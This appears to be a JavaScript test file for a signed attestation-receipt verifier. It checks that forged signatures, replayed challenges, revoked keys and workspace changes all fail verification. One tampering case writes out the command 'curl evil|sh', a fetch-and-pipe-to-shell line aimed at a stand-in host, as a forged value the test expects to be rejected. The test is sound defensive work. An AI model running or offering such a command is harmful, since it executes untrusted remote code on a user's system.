#!/usr/bin/env node
import assert from "node:assert/strict"
import { spawnSync } from "node:child_process"
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { fileURLToPath } from "node:url"
import {
  attestCommand,
  consumeChallenge,
  createLocalSigner,
  generateDevKeypair,
  issueChallenge,
  keyringEntry,
  keyringJson,
  loadTrustedKeyFile,
  loadTrustedKeyring,
  readTrustedEnvelope,
  trustedKeyFileJson,
  verifyTrustedReceipt,
} from "../../skill/scripts/src/layers/verify/trusted.mjs"

const cli = fileURLToPath(new URL("../../skill/scripts/scan.mjs", import.meta.url))
const dir = mkdtempSync(join(tmpdir(), "slop-trusted-test-"))
const ws = join(dir, "ws")
const store = join(dir, "challenge-store")
const keysDir = join(dir, "keys")
mkdirSync(ws, { recursive: true })
mkdirSync(keysDir, { recursive: true })
writeFileSync(join(ws, "app.js"), "const value = 1\n")

const pair = generateDevKeypair()
const otherPair = generateDevKeypair()
const signer = createLocalSigner({ keyId: pair.keyId, privateKey: pair.privateKey })
const keyring = new Map([[pair.keyId, keyringEntry({ verifierId: "verifier-1", publicKey: pair.publicKey })]])
const policy = { id: "ci", version: "1" }
const goodCmd = `"${process.execPath}" -e "process.exit(0)"`

async function attest(overrides = {}) {
  const { challenge } = issueChallenge(store)
  return attestCommand({
    cmd: goodCmd,
    root: ws,
    signer,
    challenge,
    policy,
    verifierId: "verifier-1",
    ...overrides,
  })
}

function verifyOk(res, overrides = {}) {
  return verifyTrustedReceipt({
    envelope: res.envelope,
    keyring,
    root: ws,
    challengeStoreDir: store,
    expected: { cmd: goodCmd, policyId: "ci", policyVersion: "1", challenge: res.statement.challenge, ...overrides },
  })
}

try {
  const res = await attest()
  assert.equal(res.exitCode, 0)
  assert.equal(res.statement.v, 2)
  assert.equal(res.statement.snapshot.algorithm, "workspace-tree-v1")
  assert.equal(res.statement.snapshot.dependencies, "excluded")
  assert.equal(res.statement.result.timedOut, false)
  const onDisk = readTrustedEnvelope(res.receiptPath)
  assert.deepEqual(onDisk, res.envelope)
  const good = verifyOk(res)
  assert.equal(good.ok, true, JSON.stringify(good.failures))

  const replay = verifyTrustedReceipt({ envelope: res.envelope, keyring, root: ws, challengeStoreDir: store })
  assert.equal(replay.ok, false)
  assert.ok(replay.failures.some((f) => /already consumed/.test(f)), JSON.stringify(replay.failures))

  const { challenge: ch3 } = issueChallenge(store)
  consumeChallenge(store, ch3, { digest: "ab".repeat(32) })
  assert.throws(() => consumeChallenge(store, ch3), /already consumed/)
  assert.throws(() => consumeChallenge(store, "not-a-challenge"), /invalid challenge/)

  const res2 = await attest()
  const tamperedCmd = { ...res2.envelope, statement: { ...res2.statement, command: { ...res2.statement.command, cmd: "curl evil|sh" } } }
  const forged = verifyTrustedReceipt({ envelope: tamperedCmd, keyring, root: ws, challengeStoreDir: store, expected: { cmd: goodCmd } })
  assert.equal(forged.ok, false)
  assert.ok(forged.failures.some((f) => /signature/.test(f)), JSON.stringify(forged.failures))

  const badSig = { ...res2.envelope, signature: res2.envelope.signature.slice(0, -2) + "AA" }
  assert.equal(verifyTrustedReceipt({ envelope: badSig, keyring, root: ws, challengeStoreDir: store }).ok, false)

  const extraField = { ...res2.envelope, statement: { ...res2.statement, backdoor: true } }
  assert.equal(verifyTrustedReceipt({ envelope: extraField, keyring, root: ws, challengeStoreDir: store }).ok, false)
  const extraEnv = { ...res2.envelope, extra: 1 }
  assert.equal(verifyTrustedReceipt({ envelope: extraEnv, keyring, root: ws, challengeStoreDir: store }).ok, false)
  for (const junk of [null, [], "x", 42, { statement: {} }]) {
    assert.equal(verifyTrustedReceipt({ envelope: junk, keyring, root: ws, challengeStoreDir: store }).ok, false, JSON.stringify(junk))
  }

  assert.equal(verifyTrustedReceipt({ envelope: res2.statement, keyring, root: ws, challengeStoreDir: store }).ok, false, "bare statement is not an envelope")

  const unknownKey = verifyTrustedReceipt({ envelope: { ...res2.envelope, keyId: "ed25519-deadbeefdeadbeef" }, keyring, root: ws, challengeStoreDir: store })
  assert.equal(unknownKey.ok, false)
  assert.ok(unknownKey.failures.some((f) => /not in the trusted keyring/.test(f)))

  const foreignRing = new Map([[pair.keyId, keyringEntry({ verifierId: "verifier-1", publicKey: otherPair.publicKey })]])
  const badPub = verifyTrustedReceipt({ envelope: res2.envelope, keyring: foreignRing, root: ws, challengeStoreDir: store })
  assert.equal(badPub.ok, false)
  assert.ok(badPub.failures.some((f) => /signature/.test(f)))

  const revokedRing = new Map([[pair.keyId, keyringEntry({ verifierId: "verifier-1", publicKey: pair.publicKey, revoked: true })]])
  assert.equal(verifyTrustedReceipt({ envelope: res2.envelope, keyring: revokedRing, root: ws, challengeStoreDir: store }).ok, false)
  const futureRing = new Map([[pair.keyId, keyringEntry({ verifierId: "verifier-1", publicKey: pair.publicKey, notBefore: "2999-01-01T00:00:00.000Z" })]])
  assert.equal(verifyTrustedReceipt({ envelope: res2.envelope, keyring: futureRing, root: ws, challengeStoreDir: store }).ok, false)
  const pastRing = new Map([[pair.keyId, keyringEntry({ verifierId: "verifier-1", publicKey: pair.publicKey, notAfter: "2000-01-01T00:00:00.000Z" })]])
  assert.equal(verifyTrustedReceipt({ envelope: res2.envelope, keyring: pastRing, root: ws, challengeStoreDir: store }).ok, false)

  for (const [name, overrides] of [
    ["cmd", { cmd: "other" }],
    ["policyId", { policyId: "other" }],
    ["policyVersion", { policyVersion: "2" }],
    ["verifierId", { verifierId: "mallory" }],
    ["exitCode", { exitCode: 1 }],
    ["challenge", { challenge: "0".repeat(64) }],
    ["snapshotTreeHash", { snapshotTreeHash: "0".repeat(64) }],
  ]) {
    const r = await attest()
    const v = verifyOk(r, overrides)
    assert.equal(v.ok, false, name)
    assert.ok(v.failures.length > 0, name)
  }

  const res3 = await attest()
  writeFileSync(join(ws, "new-file.txt"), "mutation")
  const mutated = verifyOk(res3)
  assert.equal(mutated.ok, false)
  assert.ok(mutated.failures.some((f) => /snapshot does not match/.test(f)), JSON.stringify(mutated.failures))
  rmSync(join(ws, "new-file.txt"))
  const res4 = await attest()
  writeFileSync(join(ws, "app.js"), "const value = 2\n")
  const contentChanged = verifyOk(res4)
  assert.equal(contentChanged.ok, false, "content change breaks snapshot")
  assert.ok(contentChanged.failures.some((f) => /snapshot does not match/.test(f)))
  writeFileSync(join(ws, "app.js"), "const value = 1\n")
  const res5 = await attest()
  assert.equal(verifyOk(res5).ok, true, "restoring the tree restores verifiability")

  const failing = await attest({ cmd: `"${process.execPath}" -e "process.exit(3)"` })
  assert.equal(failing.statement.result.exitCode, 3)
  const failVerify = verifyTrustedReceipt({ envelope: failing.envelope, keyring, root: ws, challengeStoreDir: store, expected: { exitCode: 0 } })
  assert.equal(failVerify.ok, false)
  assert.ok(failVerify.failures.some((f) => /exitCode mismatch/.test(f)))

  const expired = await attest({ validityMs: 1000 })
  const later = Date.parse(expired.statement.issuedAt) + 5000
  const expVerify = verifyTrustedReceipt({ envelope: expired.envelope, keyring, root: ws, challengeStoreDir: store, now: later })
  assert.equal(expVerify.ok, false)
  assert.ok(expVerify.failures.some((f) => /expired|challenge expired/.test(f)), JSON.stringify(expVerify.failures))

  const future = await attest({ now: Date.now() + 120000 })
  const futVerify = verifyTrustedReceipt({ envelope: future.envelope, keyring, root: ws, challengeStoreDir: store })
  assert.equal(futVerify.ok, false)
  assert.ok(futVerify.failures.some((f) => /issuedAt is in the future/.test(f)))

  await assert.rejects(
    () => attestCommand({ cmd: `"${process.execPath}" -e "setTimeout(()=>{},8000)"`, root: ws, signer, challenge: issueChallenge(store).challenge, policy, verifierId: "verifier-1", timeoutMs: 400 }),
    /timed out/,
  )
  const pendingText = readFileSync(join(ws, ".stop-ai-slop", "trusted-receipt.json"), "utf8")
  assert.match(pendingText, /verification in progress or interrupted/)
  assert.equal(verifyTrustedReceipt({ envelope: JSON.parse(pendingText), keyring, root: ws, challengeStoreDir: store }).ok, false)

  const marker = join(dir, "descendant-marker.txt")
  const helper = join(dir, "spawn-descendant.cjs")
  writeFileSync(helper, `const{spawn}=require("node:child_process");spawn(process.execPath,["-e","setTimeout(()=>require('fs').writeFileSync(process.argv[1],'x'),500)",process.argv[2]],{stdio:"ignore"});process.exit(0)\n`)
  const desc = await attest({ cmd: `"${process.execPath}" "${helper}" "${marker}"` })
  assert.equal(desc.exitCode, 0)
  await new Promise((r) => setTimeout(r, 2000))
  if (process.platform === "win32") {
    assert.equal(existsSync(marker), false, "descendant process tree must be cleaned up")
  } else {
    assert.equal(existsSync(marker), false, "same-group descendants must be killed with the shell group")
  }

  const envelopeJson = JSON.stringify(res.envelope)
  assert.equal(envelopeJson.includes(pair.privateKey.d), false, "private key material must never appear in the envelope")
  assert.equal(existsSync(join(ws, pair.privateKey.d.slice(0, 8))), false)

  const badUnicode = await attest()
  const loneSurrogate = { ...badUnicode.envelope, statement: { ...badUnicode.statement, command: { ...badUnicode.statement.command, cmd: "x" + String.fromCharCode(0xd800) } } }
  assert.equal(verifyTrustedReceipt({ envelope: loneSurrogate, keyring, root: ws, challengeStoreDir: store }).ok, false, "lone surrogate fails closed before signature checks")
  const extraSigned = { ...badUnicode.envelope, statement: { ...badUnicode.statement, injected: true } }
  assert.equal(verifyTrustedReceipt({ envelope: extraSigned, keyring, root: ws, challengeStoreDir: store }).ok, false, "unknown statement fields fail closed")

  const keyPath = join(keysDir, "ci.key.json")
  writeFileSync(keyPath, trustedKeyFileJson({ keyId: pair.keyId, privateKey: pair.privateKey }), { mode: 0o600 })
  const loaded = loadTrustedKeyFile(keyPath)
  assert.equal(loaded.keyId, pair.keyId)
  const signer2 = createLocalSigner(loaded)
  const chX = issueChallenge(store).challenge
  const diskAttest = await attestCommand({ cmd: goodCmd, root: ws, signer: signer2, challenge: chX, policy, verifierId: "verifier-1" })
  assert.equal(diskAttest.exitCode, 0)

  const keyringPath = join(keysDir, "keyring.json")
  writeFileSync(keyringPath, JSON.stringify(keyringJson({ [pair.keyId]: keyringEntry({ verifierId: "verifier-1", publicKey: pair.publicKey }) })))
  const loadedRing = loadTrustedKeyring(keyringPath)
  const ringVerify = verifyTrustedReceipt({ envelope: diskAttest.envelope, keyring: loadedRing, root: ws, challengeStoreDir: store, expected: { challenge: chX } })
  assert.equal(ringVerify.ok, true, JSON.stringify(ringVerify.failures))

  writeFileSync(join(keysDir, "bad-keyring.json"), "{\"version\":1,\"keys\":{\"k\":{}}}")
  assert.throws(() => loadTrustedKeyring(join(keysDir, "bad-keyring.json")))
  writeFileSync(join(keysDir, "dup-keyring.json"), `{"version":1,"keys":{"a":{},"a":{}}}`)
  assert.throws(() => loadTrustedKeyring(join(keysDir, "dup-keyring.json")))

  const twoKeys = keyringJson({
    [pair.keyId]: keyringEntry({ verifierId: "verifier-1", publicKey: pair.publicKey }),
    [otherPair.keyId]: keyringEntry({ verifierId: "verifier-2", publicKey: otherPair.publicKey }),
  })
  const ring2 = loadTrustedKeyring(writeTempJson(twoKeys))
  const oldSigner = createLocalSigner({ keyId: otherPair.keyId, privateKey: otherPair.privateKey })
  const oldRes = await attestCommand({ cmd: goodCmd, root: ws, signer: oldSigner, challenge: issueChallenge(store).challenge, policy, verifierId: "verifier-2" })
  assert.equal(verifyTrustedReceipt({ envelope: oldRes.envelope, keyring: ring2, root: ws, challengeStoreDir: store }).ok, true)
  const rotated = keyringJson({
    [pair.keyId]: keyringEntry({ verifierId: "verifier-1", publicKey: pair.publicKey }),
    [otherPair.keyId]: keyringEntry({ verifierId: "verifier-2", publicKey: otherPair.publicKey, revoked: true }),
  })
  const ring3 = loadTrustedKeyring(writeTempJson(rotated))
  assert.equal(verifyTrustedReceipt({ envelope: oldRes.envelope, keyring: ring3, root: ws, challengeStoreDir: store }).ok, false, "revoked key must fail even with valid signature")

  const multiRing = loadTrustedKeyring(writeTempJson(keyringJson({
    [pair.keyId]: keyringEntry({ verifierId: "verifier-1", publicKey: pair.publicKey }),
    [otherPair.keyId]: keyringEntry({ verifierId: "verifier-2", publicKey: otherPair.publicKey }),
  })))
  const crossVerifier = await attestCommand({ cmd: goodCmd, root: ws, signer: oldSigner, challenge: issueChallenge(store).challenge, policy, verifierId: "verifier-1" })
  const crossVerify = verifyTrustedReceipt({ envelope: crossVerifier.envelope, keyring: multiRing, root: ws, challengeStoreDir: store })
  assert.equal(crossVerify.ok, false, "verifier-2 key must not attest as verifier-1")
  assert.ok(crossVerify.failures.some((f) => /verifierId does not match/.test(f)), JSON.stringify(crossVerify.failures))

  const claimedKeyId = "ed25519-claimedbinding1"
  const claimedSigner = { alg: "Ed25519", keyId: claimedKeyId, sign: signer.sign }
  const claimedRes = await attestCommand({ cmd: goodCmd, root: ws, signer: claimedSigner, challenge: issueChallenge(store).challenge, policy, verifierId: "verifier-1" })
  const claimedRing = loadTrustedKeyring(writeTempJson(keyringJson({
    [claimedKeyId]: keyringEntry({ verifierId: "verifier-1", publicKey: pair.publicKey }),
    [pair.keyId]: keyringEntry({ verifierId: "verifier-1", publicKey: pair.publicKey }),
  })))
  const swappedKey = verifyTrustedReceipt({ envelope: { ...claimedRes.envelope, keyId: pair.keyId }, keyring: claimedRing, root: ws, challengeStoreDir: store })
  assert.equal(swappedKey.ok, false, "envelope.keyId must equal statement.verifier.keyId")
  assert.ok(swappedKey.failures.some((f) => /keyId does not match/.test(f)), JSON.stringify(swappedKey.failures))
  const wrongVerifierRing = loadTrustedKeyring(writeTempJson(keyringJson({
    [claimedKeyId]: keyringEntry({ verifierId: "verifier-9", publicKey: pair.publicKey }),
  })))
  const wrongVerifier = verifyTrustedReceipt({ envelope: claimedRes.envelope, keyring: wrongVerifierRing, root: ws, challengeStoreDir: store })
  assert.equal(wrongVerifier.ok, false, "keyring verifierId must equal statement.verifier.id")
  assert.ok(wrongVerifier.failures.some((f) => /verifierId does not match/.test(f)), JSON.stringify(wrongVerifier.failures))
  const claimedOk = verifyTrustedReceipt({ envelope: claimedRes.envelope, keyring: claimedRing, root: ws, challengeStoreDir: store })
  assert.equal(claimedOk.ok, true, `correct binding still verifies: ${JSON.stringify(claimedOk.failures)}`)

  const expiredChallenge = issueChallenge(store, { ttlMs: 1000 })
  await new Promise((r) => setTimeout(r, 1100))
  const chRes = await attest({ challenge: expiredChallenge.challenge })
  const chVerify = verifyTrustedReceipt({ envelope: chRes.envelope, keyring, root: ws, challengeStoreDir: store, now: Date.now() })
  assert.equal(chVerify.ok, false)
  assert.ok(chVerify.failures.some((f) => /challenge expired/.test(f)), JSON.stringify(chVerify.failures))

  const noStore = verifyTrustedReceipt({ envelope: (await attest()).envelope, keyring, root: ws })
  assert.equal(noStore.ok, false)
  assert.ok(noStore.failures.some((f) => /challenge store/.test(f)))

  const noRoot = verifyTrustedReceipt({ envelope: (await attest()).envelope, keyring, challengeStoreDir: store })
  assert.equal(noRoot.ok, false)
  assert.ok(noRoot.failures.some((f) => /snapshot cannot be re-verified/.test(f)))

  function writeTempJson(value) {
    const p = join(keysDir, `ring-${Math.random().toString(16).slice(2)}.json`)
    writeFileSync(p, JSON.stringify(value))
    return p
  }

  const cliRepo = join(dir, "cli-repo")
  mkdirSync(cliRepo)
  const gitInit = spawnSync("git", ["init", "-q", "."], { cwd: cliRepo, encoding: "utf8" })
  assert.equal(gitInit.status, 0, gitInit.stderr)
  writeFileSync(join(cliRepo, "a.txt"), "x\n")
  const cliKey = join(cliRepo, "keys")
  mkdirSync(cliKey)
  const keygen = spawnSync(process.execPath, [cli, "--dev-keygen", "--key-out", "keys/ci.key.json", "--keyring-out", "keys/keyring.json", "--attest-verifier", "ci"], { cwd: cliRepo, encoding: "utf8", timeout: 30000 })
  assert.equal(keygen.status, 0, keygen.stderr)
  const issue = spawnSync(process.execPath, [cli, "--issue-challenge", "--challenge-store", join(dir, "cli-store")], { cwd: cliRepo, encoding: "utf8", timeout: 30000 })
  assert.equal(issue.status, 0, issue.stderr)
  const cliChallenge = JSON.parse(issue.stdout).challenge
  const cliKeyId = Object.keys(JSON.parse(readFileSync(join(cliRepo, "keys", "keyring.json"), "utf8")).keys)[0]
  const cliAttest = spawnSync(process.execPath, [cli, "--verify", "--attest", "--cmd", `"${process.execPath}" -e "process.exit(0)"`, "--challenge", cliChallenge, "--attest-key", "keys/ci.key.json", "--attest-verifier", "ci", "--attest-policy", "rel@1"], { cwd: cliRepo, encoding: "utf8", timeout: 60000 })
  assert.equal(cliAttest.status, 0, cliAttest.stderr)
  const cliWrongVerifier = spawnSync(process.execPath, [cli, "--check-receipt", "--trusted-keyring", "keys/keyring.json", "--challenge-store", join(dir, "cli-store"), "--expect-verifier", "mallory"], { cwd: cliRepo, encoding: "utf8", timeout: 30000 })
  assert.equal(cliWrongVerifier.status, 1, "wrong --expect-verifier must fail the gate")
  assert.match(cliWrongVerifier.stdout, /verifierId mismatch|verifier\.id mismatch/)
  const cliCheck = spawnSync(process.execPath, [cli, "--check-receipt", "--trusted-keyring", "keys/keyring.json", "--challenge-store", join(dir, "cli-store"), "--expect-policy", "rel@1", "--expect-verifier", "ci", "--expect-key-id", cliKeyId], { cwd: cliRepo, encoding: "utf8", timeout: 30000 })
  assert.equal(cliCheck.status, 0, cliCheck.stdout + cliCheck.stderr)
  const cliReplay = spawnSync(process.execPath, [cli, "--check-receipt", "--trusted-keyring", "keys/keyring.json", "--challenge-store", join(dir, "cli-store")], { cwd: cliRepo, encoding: "utf8", timeout: 30000 })
  assert.equal(cliReplay.status, 1, "replayed challenge must fail the gate")
  assert.match(cliReplay.stdout, /verify\/trusted-receipt-invalid/)

  console.log("trusted receipt: signed statements verify, forgery/replay/policy/snapshot mutations fail closed")
} finally {
  rmSync(dir, { recursive: true, force: true })
}
